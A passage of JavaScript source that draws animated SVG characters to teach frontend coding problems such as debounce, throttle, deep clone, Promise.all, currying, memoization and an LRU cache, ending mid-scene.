      const person=(c)=>{const p=el(layers.cast,'g',{}),cl=col(c.col||'teal'),legs=[0,1].map(()=>el(p,'line',{stroke:cl,'stroke-width':5,'stroke-linecap':'round'})),
        arms=[0,1].map(()=>el(p,'line',{stroke:cl,'stroke-width':5,'stroke-linecap':'round'}));el(p,'ellipse',{cx:0,cy:-40,rx:17,ry:21,fill:cl});
        const hd=el(p,'g',{});el(hd,'circle',{cx:0,cy:-74,r:15,fill:cl});[-5,5].forEach(x=>el(hd,'circle',{cx:x,cy:-76,r:2.6,fill:'#0b1020'}));
        el(hd,'path',{d:'M-6 -68 Q 0 -63 6 -68',fill:'none',stroke:'#0b1020','stroke-width':2,'stroke-linecap':'round'});
        if(c.glasses)[-5,5].forEach(x=>el(hd,'circle',{cx:x,cy:-76,r:5,fill:'none',stroke:'#0b1020','stroke-width':1.5}));
        if(c.hat)el(hd,'path',{d:'M-16 -84 L16 -84 L10 -98 L-10 -98 Z',fill:'#0b1020'});
        if(c.bow)el(hd,'path',{d:'M-4 -89 L-14 -95 L-14 -83 Z M4 -89 L14 -95 L14 -83 Z',fill:C.pink});
        const name=el(p,'text',{y:18,'text-anchor':'middle','font-size':13,fill:C.mute}).text(c.name||'');
        return{p,legs,arms,hd,name};};
      const P={};for(const k in sp.cast)P[k]=person(sp.cast[k]);
      const bub={};for(const k in sp.cast){const b=el(layers.talk,'g',{});bub[k]={b,r:el(b,'rect',{y:-18,height:36,rx:12,fill:C.ink}),tail:el(b,'path',{fill:C.ink}),t:el(b,'text',{y:6,'text-anchor':'middle','font-size':15,'font-weight':600,fill:C.dark}),last:null};}
      const conf=d3.range(30).map(k=>el(layers.talk,'rect',{width:7,height:11,rx:2,fill:[C.yel,C.ok,C.teal,C.acc,C.bad,C.pink][k%6]}));
      const last={};
      return S=>{
        for(const id in R){const r=R[id],it=S.I[id],o=it.op*(1-.6*it.dim);
          if(r.k==='frame'){r.e.attr('opacity',o);r.r.attr('x',it.x).attr('y',it.y).attr('width',it.w).attr('height',it.h).attr('stroke',mix(mix(C.line,C.yel,it.hl),C.ok,it.ok));
            if(last[id+'l']!==it.t){r.l.text(it.t);last[id+'l']=it.t;}r.l.attr('x',it.x+it.w/2).attr('y',it.y-8);continue;}
          if(r.k==='line'){r.e.attr('d',`M${it.x} ${it.y} L${it.x2} ${it.y2}`).attr('stroke',col(it.col||'acc')).attr('stroke-dashoffset',1-it.draw).attr('opacity',o);continue;}
          if(r.k==='text'){if(last[id]!==it.t){r.e.text(it.t);last[id]=it.t;}r.e.attr('x',it.x).attr('y',it.y).attr('font-size',it.size||16)
            .attr('fill',it.ok?mix(col(it.col||'ink'),C.ok,it.ok):it.bad?mix(col(it.col||'ink'),C.bad,it.bad):it.hl?mix(col(it.col||'ink'),C.yel,it.hl):col(it.col||'ink')).attr('opacity',o);continue;}
          let x=it.x,y=it.y;if(it.held){const A=S.A[it.held],h=head(S,it.held,Math.max(0,A.hold.indexOf(id)));x=h.x;y=h.y;}
          if(r.k==='chip'){const sz=it.size||20,w=Math.max(40,String(it.t).length*sz*.62+20);r.e.attr('transform',`translate(${x},${y})`).attr('opacity',o);
            r.r.attr('x',-w/2).attr('y',-sz*.9).attr('width',w).attr('height',sz*1.8).attr('fill',mix(mix(col(it.col||'yel'),C.ok,it.ok),C.bad,it.bad));
            if(last[id]!==it.t){r.t.text(it.t);last[id]=it.t;}r.t.attr('y',sz*.35).attr('font-size',sz).attr('fill',C.dark);continue;}
          r.e.attr('transform',`translate(${x},${y})`).attr('opacity',o);
          r.r.attr('width',Math.max(0,it.w)).attr('height',it.h).attr('fill',it.fill?col(it.fill):mix(mix(mix(C.cell,C.hlbg,it.hl),C.okbg,it.ok),C.badbg,it.bad))
            .attr('stroke',mix(mix(mix(C.line,C.yel,it.hl),C.ok,it.ok),C.bad,it.bad));
          if(last[id]!==it.t){r.t.text(it.t);last[id]=it.t;}r.t.attr('x',it.w/2).attr('y',it.h/2+(it.size||20)*.36).attr('font-size',it.size||20).attr('fill',C.ink);
          if(r.s){if(last[id+'s']!==it.sub){r.s.text(it.sub);last[id+'s']=it.sub;}r.s.attr('x',it.w/2).attr('y',it.h+17);}
        }
        for(const k in P){const A=S.A[k],Q=P[k],sw=Math.sin(A.w)*.45,bob=-Math.abs(Math.sin(A.w))*3,up=A.hold.length>0;
          Q.p.attr('transform',`translate(${A.x},${GY-A.hop-A.jump*34+bob})`);
          Q.legs[0].attr('x1',-6).attr('y1',-22).attr('x2',-6+Math.sin(sw)*20).attr('y2',0);Q.legs[1].attr('x1',6).attr('y1',-22).attr('x2',6-Math.sin(sw)*20).attr('y2',0);
          if(up){Q.arms[0].attr('x1',-14).attr('y1',-50).attr('x2',-13).attr('y2',-94);Q.arms[1].attr('x1',14).attr('y1',-50).attr('x2',13).attr('y2',-94);}
          else{Q.arms[0].attr('x1',-14).attr('y1',-50).attr('x2',-24-Math.sin(sw)*6).attr('y2',-26);Q.arms[1].attr('x1',14).attr('y1',-50).attr('x2',24+Math.sin(sw)*6).attr('y2',-26);}
          const sh=A.shake>0&&A.shake<1?Math.sin(A.shake*Math.PI*6)*5:0,nd=A.nod>0&&A.nod<1?Math.sin(A.nod*Math.PI*4)*4:0;Q.hd.attr('transform',`translate(${sh},${nd})`);
          Q.name.attr('opacity',A.jump?0:1);
          const B=bub[k],c=sp.cast[k];if(B.last!==A.bub){B.t.text(A.bub);B.last=A.bub;B.w=Math.max(60,A.bub.length*9.2+26);B.r.attr('x',-B.w/2).attr('width',B.w);}
          const by=c.by!=null?c.by:GY-150-A.hop-A.jump*34-(A.hold.length?A.hold.length*34:0),bx=Math.max(B.w/2+4,Math.min(W-B.w/2-4,A.x+(c.bx||0)));
          const tx=Math.max(-B.w/2+14,Math.min(B.w/2-14,A.x-bx));B.tail.attr('d',`M${tx-8} 17 L${tx} 30 L${tx+8} 17 Z`).attr('opacity',c.by!=null?0:1);
          B.b.attr('transform',`translate(${bx},${by})`).attr('opacity',A.bop);}
        conf.forEach((r,k)=>{const t=S.party;if(!(t>0&&t<1)){r.attr('opacity',0);return;}const x0=60+((k*97)%(W-120)),sp2=.6+((k*37)%10)/12;
          r.attr('opacity',t>.8?(1-t)/.2:1).attr('transform',`translate(${x0+Math.sin(t*9+k)*14},${-20+t*300*sp2}) rotate(${t*540*sp2+k*40})`);});
      };
    }
  };
  return F;
}
// The characters' scripts for every coding problem except two sum (which is in pfilm.js).
// Each scene: a cast on the ground line (y 300), items above it, and steps of
// [caption, ms, ...actions]. Actions are listed in pkit.js.
const pfBox=(x,y,t,o)=>Object.assign({k:'box',x,y,t},o||{});
const pfChip=(x,y,t,o)=>Object.assign({k:'chip',x,y,t},o||{});
const pfText=(x,y,t,o)=>Object.assign({k:'text',x,y,t},o||{});
const pfFrame=(x,y,w,h,t,o)=>Object.assign({k:'frame',x,y,w,h,t},o||{});
const pfLine=(x,y,x2,y2,o)=>Object.assign({k:'line',x,y,x2,y2,draw:0},o||{});
const pfAdd=(id,sc)=>{PFILM[id]=pfScene(sc);};

// ---------- Frontend classics ----------
pfAdd('debounce',(()=>{
  const I={track:pfFrame(150,40,300,26,'300 ms timer'),bar:pfBox(150,40,'',{w:0,h:26,fill:'acc',size:12}),
    out:pfFrame(470,40,160,130,'save() runs'),wait:pfText(300,118,'waiting call',{anchor:'middle',col:'mute',size:13,op:0})};
  const keys=['h','he','hel','hell','hello'];keys.forEach((k,i)=>{I['k'+i]=pfChip(80,190,`"${k}"`,{op:0,size:17});});
  const press=(i,first)=>[
    [`Key ${i+1}: Tia types "${keys[i]}", which calls save("${keys[i]}").`,1000,['hop','tia'],['pick','tia','k'+i],['set','bar',{w:0}],
      ...(first?[['say','bell','Timer starts.']]:[['say','bell','clearTimeout! Start again.'],['set','k'+(i-1),{bad:1}],['hide','k'+(i-1)]])],
    ['The call waits while the timer runs.',800,['drop','tia','k'+i,300,96],['show','wait'],['set','bar',{w:100}],['hush','bell']]];
  const fire=(i,y)=>[
    ['300 ms pass with no new key. The timer fills up.',1500,['set','bar',{w:300}],['say','bell','300 ms of quiet!']],
    [`The timer fires: save("${keys[i]}") runs, with the last key only.`,1300,['move','k'+i,550,y,40],['hide','wait'],['jump','bell'],['hush','bell']]];
  return{title:'Watch Tia and Bell debounce a search box',sub:'save = debounce(save, 300). Tia types; Bell runs save only after 300 ms with no typing.',
    cast:{tia:{name:'Tia types',col:'teal',x:80},bell:{name:'Bell, the timer',col:'acc',glasses:1,x:560}},items:I,
    steps:[['Tia types in a search box. Every key calls save(), but Bell waits for 300 ms of quiet first.',2000,['say','bell','I wait for quiet.']],
      ...press(0,1),...press(1),...press(2),...fire(2,85),
      ['Tia starts typing again.',700,['set','bar',{w:0}]],...press(3,1),...press(4),...fire(4,130),
      ['5 calls, 2 runs. clearTimeout(timer) then setTimeout(…, wait) is the whole trick.',2600,['party']]]};
})());

pfAdd('throttle',(()=>{
  const I={track:pfFrame(150,40,300,26,'time since the last run (100 ms)'),bar:pfBox(150,40,'',{w:0,h:26,fill:'coral'}),
    out:pfFrame(470,40,160,130,'fn runs')};
  for(let i=0;i<6;i++)I['e'+i]=pfChip(90,190,'scroll',{op:0,size:15});
  const go=(i,y)=>[[`Event ${i+1} arrives and the gate is open.`,900,['hop','sam'],['pick','sam','e'+i],['say','gus','Open. Run it!']],
    ['fn runs now, and the gate closes for 100 ms.',1000,['give','sam','gus','e'+i],['set','bar',{w:0}]],
    ['',800,['drop','gus','e'+i,550,y],['hush','gus'],['set','bar',{w:40}]]];
  const no=(i,w)=>[[`Event ${i+1} comes too soon.`,800,['hop','sam'],['pick','sam','e'+i],['set','bar',{w}]],
    ['Gus ignores it: less than 100 ms since the last run.',900,['shake','gus'],['say','gus','Too soon!'],['set','e'+i,{bad:1}],['hide','e'+i]]];
  return{title:'Watch Sam and Gus throttle scroll events',sub:'onScroll = throttle(fn, 100). Gus lets one call through, then ignores calls for 100 ms.',
    cast:{sam:{name:'Sam scrolls',col:'teal',x:90},gus:{name:'Gus, the gate',col:'acc',glasses:1,x:380}},items:I,
    steps:[['Sam scrolls, which fires lots of events. Gus lets fn run at most once every 100 ms.',1900,['say','gus','One per 100 ms.']],
      ...go(0,85),...no(1,110),...no(2,190),...no(3,270),
      ['100 ms have passed since the last run, so the gate opens again.',1100,['set','bar',{w:300}],['say','gus','Open again.']],
      ...go(4,130),...no(5,120),
      ['6 events, 2 runs. Compare Date.now() with the last run, and skip calls inside the wait.',2400,['party'],['hush','gus']]]};
})());

pfAdd('deep-clone',(()=>{
  const xs=[20,96,172,248,316,392],ws=[64,64,64,56,64,80],ts=['{ }','n: 1','[ ]','1','{ }','x: 2'],subs=['a','n','list','list[0]','list[1]','x'];
  const I={la:pfText(20,22,'a (the original)',{col:'mute',size:13}),lb:pfText(20,112,'b (the copy)',{col:'mute',size:13}),
    seen:pfFrame(490,30,140,130,'seen (Map)'),s0:pfText(500,62,'a → b',{size:14,op:0}),s1:pfText(500,92,'list → copy',{size:14,op:0}),s2:pfText(500,122,'{x} → copy',{size:14,op:0})};
  xs.forEach((x,i)=>{I['o'+i]=pfBox(x,30,ts[i],{w:ws[i],h:40,size:16,sub:subs[i]});I['c'+i]=pfBox(x,120,ts[i],{w:ws[i],h:40,size:16,op:0});
    I['p'+i]=pfChip(x+ws[i]/2,50,ts[i],{op:0,size:15});});
  const cx=i=>xs[i]+ws[i]/2;
  const copy=(i,cap,say,seenId)=>[[cap,1100,['walk','cora',cx(i)],['set','o'+i,{hl:1}]],
    ['',800,['pick','cora','p'+i]],
    ['',800,['drop','cora','p'+i,cx(i),140],['set','o'+i,{hl:0}],...(seenId?[['show',seenId]]:[])],
    ['',300,['show','c'+i],['hide','p'+i]]];
  return{title:'Watch Cora make a deep copy',sub:'b = deepClone(a), where a = { n: 1, list: [1, { x: 2 }] }. Cora copies every level.',
    cast:{cora:{name:'Cora copies',col:'teal',x:40}},items:I,
    steps:[['Cora copies a level by level, so the copy shares nothing with the original.',1800],
      ...copy(0,'a is an object: make a new { } and note a → b in seen.','New object!','s0'),
      ...copy(1,'n is a number. Primitives are copied as they are.','1 stays 1'),
      ...copy(2,'list is an array: make a new [ ] and copy its items.','New array!','s1'),
      ...copy(3,'1 is a number: copy it as it is.','1 stays 1'),
      ...copy(4,'list[1] is an object: another new { }.','New object!','s2'),
      ...copy(5,'x is a number: copy it.','2 stays 2'),
      ['Now change the copy: b.list[1].x = 99.',1500,['set','c5',{t:'x: 99',bad:1}],['say','cora','Only the copy changes.']],
      ['The original still says x: 2, because nothing is shared.',1600,['set','o5',{ok:1}]],
      ['If an object points back to itself, seen already has its copy, so the loop stops there.',2600,['hush','cora'],['set','seen',{hl:1}]]]};
})());

pfAdd('promise-all',(()=>{
  const I={res:pfFrame(360,30,270,80,'results (by index)'),done:pfText(20,40,'done: 0 of 3',{size:16}),fin:pfText(20,72,'resolve(["A", "B", "C"])',{size:16,col:'ok',op:0})};
  [0,1,2].forEach(i=>{I['s'+i]=pfBox(375+i*85,48,'',{w:70,h:44,sub:'['+i+']',size:18});I['c'+i]=pfChip(60+i*70,190,'ABC'[i],{op:0});});
  return{title:'Watch three tasks race into Promise.all',sub:'promiseAll([taskA, taskB, taskC]). They finish in any order; the results keep the original order.',
    cast:{t0:{name:'task 0',col:'teal',x:60},t1:{name:'task 1',col:'coral',x:130},t2:{name:'task 2',col:'pink',x:200},pia:{name:'Pia collects',col:'acc',glasses:1,x:580}},items:I,
    steps:[['Three tasks start at the same time. Each one will bring back a result.',1600,['pick','t0','c0'],['pick','t1','c1'],['pick','t2','c2']],
      ['They run. Task 2 is the fastest.',1500,['walk','t2',500],['walk','t0',300],['walk','t1',240]],
      ['Task 2 finishes first. Pia puts its result in slot 2, not slot 0.',1200,['give','t2','pia','c2'],['say','pia','Yours goes in [2].']],
      ['',800,['drop','pia','c2',580,70],['set','done',{t:'done: 1 of 3'}],['walk','t2',440]],
      ['Task 0 finishes next and goes in slot 0.',1200,['walk','t0',500],['walk','t1',340],['hush','pia']],
      ['',900,['give','t0','pia','c0'],['say','pia','[0].']],
      ['',800,['drop','pia','c0',410,70],['set','done',{t:'done: 2 of 3'}],['walk','t0',360]],
      ['Task 1 finishes last and fills slot 1.',1200,['walk','t1',500],['hush','pia']],
      ['',900,['give','t1','pia','c1'],['say','pia','[1].']],
      ['',800,['drop','pia','c1',495,70],['set','done',{t:'done: 3 of 3'}]],
      ['All 3 done, so resolve. The order matches the input, not the finish order.',2000,['show','fin'],['set','res',{ok:1}],['jump','pia'],['say','pia','All done!'],['party']],
      ['If any task rejects, Promise.all rejects straight away. An empty list resolves to [].',2400,['hush','pia']]]};
})());

pfAdd('flatten',(()=>{
  const I={f1:pfFrame(20,24,340,116,''),f2:pfFrame(96,36,252,94,''),f3:pfFrame(172,48,166,72,''),f4:pfFrame(248,58,80,54,''),
    out:pfFrame(390,30,240,70,'out'),n1:pfBox(36,62,'1',{w:48,h:40}),n2:pfBox(112,62,'2',{w:48,h:40}),n3:pfBox(188,62,'3',{w:48,h:40}),n4:pfBox(264,63,'4',{w:48,h:40})};
  const take=(id,cx,k,cap)=>[[cap,1000,['walk','fay',cx]],['',900,['hop','fay'],['move',id,402+k*56,45,50]]];
  return{title:'Watch Fay unpack nested arrays',sub:'flatten([1, [2, [3, [4]]]]). Every box inside a box gets opened the same way.',
    cast:{fay:{name:'Fay unpacks',col:'teal',x:40}},items:I,
    steps:[['Fay walks through the array. Numbers go straight to out; boxes get opened.',1800],
      ...take('n1',60,0,'1 is a number: push it to out.'),
      ['An array! Fay calls flatten on it, one level deeper.',1300,['walk','fay',140],['say','fay','Open it up!'],['hide','f1']],
      ...take('n2',136,1,'2 is a number: push it.'),
      ['Another array: flatten again.',1100,['hide','f2'],['say','fay','And again!']],
      ...take('n3',212,2,'3 goes to out.'),
      ['One more array inside.',1000,['hide','f3']],
      ...take('n4',288,3,'4 goes to out.'),
      ['Done: [1, 2, 3, 4]. With depth = 1 Fay would stop after one box: [1, 2, [3, [4]]].',2600,['hide','f4'],['set','out',{ok:1}],['hush','fay'],['jump','fay'],['party']]]};
})());

pfAdd('curry',(()=>{
  const I={m:pfFrame(330,30,290,90,'add(a, b, c) needs 3 arguments'),call:pfText(20,40,'',{size:18}),res:pfText(345,160,'1 + 2 + 3 = 6',{size:22,col:'ok',bold:1,op:0})};
  ['a','b','c'].forEach((n,i)=>{I['s'+n]=pfBox(350+i*90,50,'',{w:70,h:46,sub:n});I['v'+i]=pfChip(80,190,String(i+1),{op:0});});
  const give=(i,cap,say)=>[[cap,1000,['set','call',{t:['add(1)','add(1)(2)','add(1)(2)(3)'][i]}],['hop','kim'],['pick','kim','v'+i]],
    ['',900,['drop','kim','v'+i,385+i*90,73],['say','cal',say]]];
  return{title:'Watch Kim and Cal curry a function',sub:'add = curry((a, b, c) => a + b + c). Cal collects arguments until there are 3.',
    cast:{kim:{name:'Kim calls',col:'teal',x:80},cal:{name:'Cal collects',col:'acc',glasses:1,x:270}},items:I,
    steps:[['Cal keeps collecting arguments until he has fn.length of them, which is 3.',1800,['say','cal','I need 3.']],
      ...give(0,'add(1): one argument.','1 of 3. Give me more!'),
      ['Not enough yet, so curry returns a new function that waits for more.',1500],
      ...give(1,'(2): now two.','2 of 3. One more!'),
      ...give(2,'(3): that makes three.','3 of 3. Run it!'),
      ['3 arguments, so curry calls fn(1, 2, 3).',1300,['set','m',{ok:1}],['show','res'],['jump','cal'],['party']],
      ['add(1, 2)(3) and add(1)(2, 3) give 6 too: only the count matters.',2400,['hush','cal']]]};
})());

pfAdd('memoize',(()=>{
  const I={cache:pfFrame(170,20,250,110,'cache (Map)'),e1:pfText(185,60,'"[4]" → 16',{size:16,op:0}),e2:pfText(185,95,'"[5]" → 25',{size:16,op:0}),
    q1:pfChip(70,190,'f(4)',{op:0,size:16}),q2:pfChip(70,190,'f(4)',{op:0,size:16}),q3:pfChip(70,190,'f(5)',{op:0,size:16}),
    a1:pfChip(540,190,'16',{op:0}),a2:pfChip(300,190,'16',{op:0}),a3:pfChip(540,190,'25',{op:0})};
  return{title:'Watch Mo the cache save Chef some work',sub:'fast = memoize(slowSquare). The first call is slow; the same call again comes from the cache.',
    cast:{kai:{name:'Kai calls',col:'teal',x:70},mo:{name:'Mo, the cache',col:'acc',glasses:1,x:300},chef:{name:'slowSquare',col:'coral',hat:1,x:540}},items:I,
    steps:[['Kai asks for answers. Mo keeps a cache so Chef never does the same work twice.',1800],
      ['Kai calls f(4).',900,['pick','kai','q1']],
      ['',900,['give','kai','mo','q1']],
      ['Mo makes the key "[4]" and checks the cache. It is not there.',1300,['shake','mo'],['say','mo','"[4]"? Not cached.']],
      ['So Mo calls the real function. Chef works it out slowly.',1500,['give','mo','chef','q1'],['say','chef','Thinking… 4 × 4'],['hush','mo']],
      ['Chef returns 16. Mo stores "[4]" → 16 before passing it on.',1300,['hide','q1'],['pick','chef','a1'],['hush','chef']],
      ['',900,['give','chef','mo','a1'],['show','e1']],
      ['',900,['give','mo','kai','a1']],
      ['Kai calls f(4) again.',900,['hide','a1'],['pick','kai','q2']],
      ['Mo finds "[4]" in the cache and answers at once. Chef is not called.',1500,['give','kai','mo','q2'],['set','e1',{hl:1}],['say','mo','Cached: 16!'],['say','chef','Zzz…']],
      ['',900,['hide','q2'],['pick','mo','a2'],['set','e1',{hl:0}]],
      ['',900,['give','mo','kai','a2'],['hush','mo'],['hush','chef']],
      ['f(5) is a new key, so Chef works once more and Mo saves it.',1500,['hide','a2'],['pick','kai','q3'],['say','mo','"[5]"? New.']],
      ['',1000,['give','kai','chef','q3'],['say','chef','5 × 5…'],['hush','mo']],
      ['',900,['hide','q3'],['pick','chef','a3'],['show','e2'],['hush','chef']],
      ['Same arguments, same key, no extra work. That is memoization.',2200,['give','chef','kai','a3'],['party']]]};
})());

pfAdd('once',(()=>{
  const I={done:pfBox(150,40,'done: false',{w:150,h:40,size:16}),res:pfBox(320,40,'result: —',{w:150,h:40,size:16}),
    log:pfFrame(490,30,140,90,'console'),l1:pfText(505,70,'setup',{size:16,op:0}),r1:pfChip(400,190,'42',{op:0}),r2:pfChip(400,190,'42',{op:0}),r3:pfChip(400,190,'42',{op:0})};
  return{title:'Watch Gil make sure setup runs once',sub:'init = once(setup). The first call runs setup; every later call gets the same result.',
    cast:{ola:{name:'Ola calls',col:'teal',x:70},gil:{name:'Gil guards',col:'acc',glasses:1,x:420}},items:I,
    steps:[['Gil guards setup. It may run one time only.',1600,['say','gil','Only once!']],
      ['Ola calls init() for the first time.',1100,['walk','ola',290],['hush','gil']],
      ['done is false, so Gil runs setup. It logs "setup" and returns 42.',1600,['say','gil','First time. Run it!'],['show','l1'],['set','log',{hl:1}]],
      ['Gil sets done = true and keeps result = 42.',1300,['set','done',{t:'done: true',ok:1}],['set','res',{t:'result: 42',ok:1}],['set','log',{hl:0}]],
      ['',900,['pick','gil','r1']],['',900,['give','gil','ola','r1'],['hush','gil']],
      ['Ola calls init() again.',1100,['hide','r1'],['hop','ola']],
      ['done is true, so setup does not run. Gil just hands back 42.',1600,['shake','gil'],['say','gil','Already done. Here: 42.'],['set','done',{hl:1}]],
      ['',900,['pick','gil','r2']],['',900,['give','gil','ola','r2'],['set','done',{hl:0}]],
      ['Any number of calls, one setup. The console still shows one line.',2200,['hide','r2'],['hush','gil'],['set','l1',{ok:1}],['party']]]};
})());

pfAdd('event-emitter',(()=>{
  const I={board:pfFrame(20,24,600,80,'events: "save" → [ … ]'),s1:pfBox(36,46,'logger',{w:120,h:40,size:16,op:0}),s2:pfBox(166,46,'saver',{w:120,h:40,size:16,op:0}),
    s3:pfBox(296,46,'once-er',{w:120,h:40,size:16,op:0}),ret:pfText(440,74,'',{size:16,col:'ok'})};
  return{title:'Watch Emi call her listeners',sub:'An EventEmitter keeps a list of listeners for each event and calls them in order.',
    cast:{emi:{name:'Emi emits',col:'acc',glasses:1,x:80},l1:{name:'logger',col:'teal',x:250},l2:{name:'saver',col:'coral',x:360},l3:{name:'once-er',col:'pink',bow:1,x:470}},items:I,
    steps:[['Emi keeps a list of listeners for the "save" event.',1600],
      ['on("save", logger) adds logger to the end of the list.',1200,['say','l1','Add me!'],['show','s1']],
      ['on("save", saver) adds saver after it.',1200,['hush','l1'],['say','l2','Me too!'],['show','s2']],
      ['once("save", onceEr) adds a wrapper that removes itself after one run.',1400,['hush','l2'],['say','l3','Just once!'],['show','s3']],
      ['emit("save") calls them in the order they were added.',1100,['hush','l3'],['say','emi','save!']],
      ['logger runs first…',700,['jump','l1'],['set','s1',{hl:1}]],['…then saver…',700,['jump','l2'],['set','s2',{hl:1},],['set','s1',{hl:0}]],
      ['…then once-er, which takes itself off the list.',1100,['jump','l3'],['set','s2',{hl:0}],['set','s3',{bad:1}],['hide','s3'],['set','ret',{t:'returns true'}]],
      ['off("save", saver) removes saver.',1300,['hush','emi'],['shake','l2'],['set','s2',{bad:1}],['hide','s2'],['set','ret',{t:''}]],
      ['emit("save") again: only logger is left.',1300,['say','emi','save!'],['jump','l1'],['set','ret',{t:'returns true'}]],
      ['emit("load") has no listeners, so emit returns false.',1800,['say','emi','load?'],['set','ret',{t:'returns false',bad:1}],['party']]]};
})());

pfAdd('deep-equal',(()=>{
  const A=[['{ }','a'],['x:1',''],['y:[ ]',''],['2','y[0]'],['3','y[1]']],B=[['{ }','b'],['x:1',''],['y:[ ]',''],['2','y[0]'],['4','y[1]']];
  const I={res:pfText(320,180,'',{anchor:'middle',size:22,bold:1})},ax=i=>16+i*60,bxp=i=>330+i*60;
  A.forEach((v,i)=>{I['a'+i]=pfBox(ax(i),40,v[0],{w:56,h:40,size:14,sub:v[1]});I['b'+i]=pfBox(bxp(i),40,B[i][0],{w:56,h:40,size:14,sub:B[i][1]});});
  const cmp=(i,cap,sd,sq,ok)=>[[cap,1100,['walk','dee',ax(i)+28],['walk','quinn',Math.min(bxp(i)+28,590)],['set','a'+i,{hl:1}],['set','b'+i,{hl:1}],['say','dee',sd],['say','quinn',sq]],
    ['',800,['set','a'+i,ok?{hl:0,ok:1}:{hl:0,bad:1}],['set','b'+i,ok?{hl:0,ok:1}:{hl:0,bad:1}],...(ok?[['nod','dee'],['nod','quinn']]:[['shake','dee'],['shake','quinn']])]];
  return{title:'Watch Dee and Quinn compare two objects',sub:'deepEqual(a, b) with a = { x: 1, y: [2, 3] } and b = { x: 1, y: [2, 4] }.',
    cast:{dee:{name:'Dee (a)',col:'teal',x:44},quinn:{name:'Quinn (b)',col:'coral',x:358}},items:I,
    steps:[['Dee walks through a while Quinn walks through b, in step.',1600],
      ...cmp(0,'Both are plain objects with the same 2 keys.','object, 2 keys','object, 2 keys',1),
      ...cmp(1,'x: 1 === 1.','1','1',1),
      ...cmp(2,'y: both are arrays of length 2, so look inside.','array of 2','array of 2',1),
      ...cmp(3,'y[0]: 2 === 2.','2','2',1),
      ...cmp(4,'y[1]: 3 is not 4.','3','4',0),
      ['One difference anywhere makes the whole answer false.',1800,['set','res',{t:'deepEqual → false',bad:1}],['hush','dee'],['hush','quinn']],
      ['Two NaN values count as equal (Object.is), and an array never equals a plain object.',2400]]};
})());

pfAdd('get-path',(()=>{
  const I={path:pfText(20,30,'path "a.b[0].c" → keys',{size:16,col:'mute'}),res:pfText(20,200,'',{size:20,bold:1})};
  ['a','b','0','c'].forEach((k,i)=>{I['k'+i]=pfChip(260+i*60,24,k,{op:0,size:16});});
  const rooms=[['obj',20],['a',140],['b',260],['[0]',380],['c: 3',500]];
  rooms.forEach(([t,x],i)=>{I['r'+i]=pfBox(x,80,t,{w:i===4?110:90,h:44,size:17});if(i)I['l'+i]=pfLine(rooms[i-1][1]+90,102,x,102,{col:'line',draw:1,sw:2});});
  const step=(i,cap)=>[[cap,1000,['walk','pat',rooms[i][1]+45],['set','k'+(i-1),{ok:1}],['set','r'+i,{hl:1}],['set','r'+(i-1),{hl:0}]]];
  return{title:'Watch Pat follow a path into an object',sub:'get(o, "a.b[0].c") with o = { a: { b: [{ c: 3 }] } }. Pat follows one key at a time.',
    cast:{pat:{name:'Pat follows the path',col:'teal',x:65}},items:I,
    steps:[['First the path string is split into keys: "a", "b", "0", "c".',1600,['show','k0'],['show','k1'],['show','k2'],['show','k3']],
      ['Pat starts at the object itself.',900,['set','r0',{hl:1}]],
      ...step(1,'Key "a": go into o.a.'),...step(2,'Key "b": go into o.a.b, an array.'),...step(3,'Key "0": take the first item.'),...step(4,'Key "c": the value is 3.'),
      ['The path ends on 3, so get returns 3.',1500,['set','r4',{ok:1}],['set','res',{t:'get(o, "a.b[0].c") → 3',ok:1}],['jump','pat']],
      ['Now get(o, "a.x.y", "none").',1200,['walk','pat',185],['set','k1',{t:'x',ok:0}],['set','k2',{t:'y',ok:0}],['hide','k3'],['set','r4',{ok:0,dim:1}],['set','r3',{dim:1,hl:0}],['set','r2',{t:'x ?',hl:0}],['set','res',{t:'',ok:0}]],
      ['o.a has no x, so the value is undefined.',1300,['walk','pat',305],['set','r2',{bad:1}],['shake','pat'],['say','pat','No x here!']],
      ['undefined part way means return the default.',2000,['set','res',{t:'get(o, "a.x.y", "none") → "none"',bad:1}],['hush','pat']]]};
})());

pfAdd('compose',(()=>({title:'Watch a value pass through composed functions',sub:'compose(f, g, h)(3) = f(g(h(3))). The value starts at the right, with h.',
  cast:{f:{name:'f: n − 1',col:'coral',x:120},g:{name:'g: n × 2',col:'pink',x:300},h:{name:'h: n + 1',col:'acc',glasses:1,x:480}},
  items:{eq:pfText(20,34,'compose(f, g, h)(3)',{size:18}),v:pfChip(600,180,'3'),res:pfText(20,74,'= f(g(h(3))) = 7',{size:18,col:'ok',bold:1,op:0})},
  steps:[['compose runs the functions from right to left, like reduceRight.',1700],
    ['3 goes to h first.',1000,['move','v',480,182,40]],
    ['h adds 1: 4.',1100,['hop','h'],['say','h','3 + 1 = 4'],['set','v',{t:'4'}]],
    ['h passes 4 on to g.',1000,['move','v',300,182,40],['hush','h']],
    ['g doubles it: 8.',1100,['hop','g'],['say','g','4 × 2 = 8'],['set','v',{t:'8'}]],
    ['g passes 8 on to f.',1000,['move','v',120,182,40],['hush','g']],
    ['f subtracts 1: 7.',1100,['hop','f'],['say','f','8 − 1 = 7'],['set','v',{t:'7'}]],
    ['The result is 7. With no functions at all, compose returns the input unchanged.',2400,['show','res'],['set','v',{ok:1}],['party'],['hush','f']]]}))());

pfAdd('lru-cache',(()=>{
  const sx=[252,372],I={cmd:pfText(20,40,'',{size:18}),shelf:pfFrame(240,30,250,76,'capacity 2: oldest ← → newest'),
    c1:pfBox(sx[0],44,'1: "a"',{w:108,h:48,size:17,op:0}),c2:pfBox(sx[1],44,'2: "b"',{w:108,h:48,size:17,op:0}),c3:pfBox(510,44,'3: "c"',{w:108,h:48,size:17,op:0})};
  return{title:'Watch Lu run an LRU cache',sub:'c = new LRUCache(2). Lu keeps the newest items and drops the one used longest ago.',
    cast:{lu:{name:'Lu keeps the shelf',col:'acc',glasses:1,x:110}},items:I,
    steps:[['Lu has room for 2 items. The left end is the oldest, the right end the newest.',1800],
      ['put(1, "a").',1100,['set','cmd',{t:'put(1, "a")'}],['show','c1']],
      ['put(2, "b") goes in as the newest.',1100,['set','cmd',{t:'put(2, "b")'}],['show','c2']],
      ['get(1) returns "a", and reading it makes key 1 the newest.',1500,['set','cmd',{t:'get(1) → "a"'}],['set','c1',{hl:1}],['say','lu','"a", and 1 is fresh now.']],
      ['',1000,['move','c1',sx[1],44,60],['move','c2',sx[0],44],['set','c1',{hl:0}]],
      ['put(3, "c") makes 3 items, one over capacity.',1300,['set','cmd',{t:'put(3, "c")'}],['show','c3'],['say','lu','Too many!']],
      ['The oldest is key 2, so Lu drops it.',1300,['set','c2',{bad:1}],['move','c2',260,190,20],['hide','c2'],['shake','lu']],
